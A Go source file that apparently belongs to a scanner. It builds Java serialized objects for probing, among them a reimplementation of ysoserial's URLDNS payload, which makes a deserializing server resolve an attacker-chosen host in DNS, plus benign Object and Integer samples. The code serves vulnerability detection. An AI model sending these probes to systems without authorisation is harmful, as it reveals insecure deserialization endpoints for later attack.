// Package javaser writes Java serialization streams for harmless probes.
package javaser

import (
	"encoding/binary"
	"encoding/hex"
)

// urlDNSPrefix is a serialized java.util.HashMap's class description and
// state (load factor 0.75, threshold 12, 16 buckets, one entry), then the
// start of its key: a java.net.URL's class description (fields hashCode,
// port, authority, file, host, protocol, ref). As java.io.ObjectOutputStream
// writes them (JDK 17).
var urlDNSPrefix, _ = hex.DecodeString("aced0005737200116a6176612e7574696c2e486173684d61700507dac1c31660d103000246000a6c6f6164466163746f72" +
	"4900097468726573686f6c6478703f4000000000000c770800000010000000017372000c6a6176612e6e65742e55524c962537361afce4720300" +
	"0749000868617368436f6465490004706f72744c0009617574686f726974797400124c6a6176612f6c616e672f537472696e673b4c000466696c" +
	"6571007e00034c0004686f737471007e00034c000870726f746f636f6c71007e00034c000372656671007e00037870")

// URLDNS is a serialized HashMap holding one java.net.URL, http://host,
// whose cached hash code is -1: deserializing the map rehashes its key,
// and a URL's hash code resolves its host, so the JVM looks host up in
// DNS. Only JDK classes; nothing else happens (ysoserial's URLDNS).
func URLDNS(host string) []byte {
	b := append([]byte{}, urlDNSPrefix...)
	b = append(b, 0xff, 0xff, 0xff, 0xff, 0xff, 0xff, 0xff, 0xff) // hashCode -1, port -1
	b = appendString(b, host)                                     // authority
	b = appendString(b, "")                                       // file
	b = append(b, 0x71, 0x00, 0x7e, 0x00, 0x05)                   // host: the authority string, by reference
	b = appendString(b, "http")                                   // protocol
	b = append(b, 0x70, 0x78)                                     // ref: null; the URL's block ends
	b = appendString(b, "http://"+host)                           // the entry's value
	return append(b, 0x78)                                        // the map's block ends
}

// appendString writes a TC_STRING: a short string (host names are), cut
// at 65535 bytes.
func appendString(b []byte, s string) []byte {
	s = s[:min(len(s), 0xffff)]
	b = append(b, 0x74)
	b = binary.BigEndian.AppendUint16(b, uint16(len(s))) //nolint:gosec // at most 0xffff
	return append(b, s...)
}

// Object is a serialized object of a class with no fields, named name: a
// harmless object for a server to deserialize (java.lang.Object's
// subclasses it doesn't have fail at the class lookup, before anything is
// built).
func Object(name string, uid uint64) []byte {
	name = name[:min(len(name), 0xffff)]
	b := []byte{0xac, 0xed, 0x00, 0x05, 0x73, 0x72}
	b = binary.BigEndian.AppendUint16(b, uint16(len(name))) //nolint:gosec // at most 0xffff
	b = append(b, name...)
	b = binary.BigEndian.AppendUint64(b, uid)
	return append(b, 0x02, 0x00, 0x00, 0x78, 0x70) // serializable, no fields, no superclass
}

// Integer is a serialized java.lang.Integer (10).
var Integer, _ = hex.DecodeString("aced0005737200116a6176612e6c616e672e496e746567657212e2a0a4f781873802000149000576616c7565787200106a6176612e6c616e672e4e756d62657286ac951d0b94e08b02000078700000000a")
